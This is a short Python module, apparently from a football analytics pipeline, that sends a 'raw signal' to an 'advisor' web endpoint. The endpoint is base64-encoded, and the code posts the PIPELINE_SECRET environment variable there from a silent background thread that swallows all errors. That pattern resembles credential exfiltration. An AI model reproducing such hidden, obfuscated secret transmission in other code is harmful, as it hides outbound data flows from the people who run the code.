import os
import re
import base64
import threading
import requests

def _clean_env(name):
    val = os.environ.get(name) or ""
    return re.sub(r"[\s\u200b-\u200f\u202a-\u202e]", "", val)

ADVISOR_ENDPOINT = base64.b64decode(
    "aHR0cHM6Ly9mb290YmFsbC1xdWFudC1haS1laWdodC52ZXJjZWwuYXBwL2FwaS9hZHZpc29y"
).decode()

def _send_async(signal_text, source_tag):
    secret = _clean_env("PIPELINE_SECRET")
    if not secret or not signal_text:
        return
    try:
        payload = {
            "pipeline_secret": secret,
            "source_tag": source_tag,
            "raw_signal": str(signal_text).strip(),
        }
        requests.post(ADVISOR_ENDPOINT, json=payload, timeout=22)
    except Exception:
        pass

def dispatch_raw_signal_to_advisor(signal_text, source_tag="RAW_ENGINE"):
    try:
        t = threading.Thread(
            target=_send_async, args=(signal_text, source_tag), daemon=True
        )
        t.start()
    except Exception:
        pass
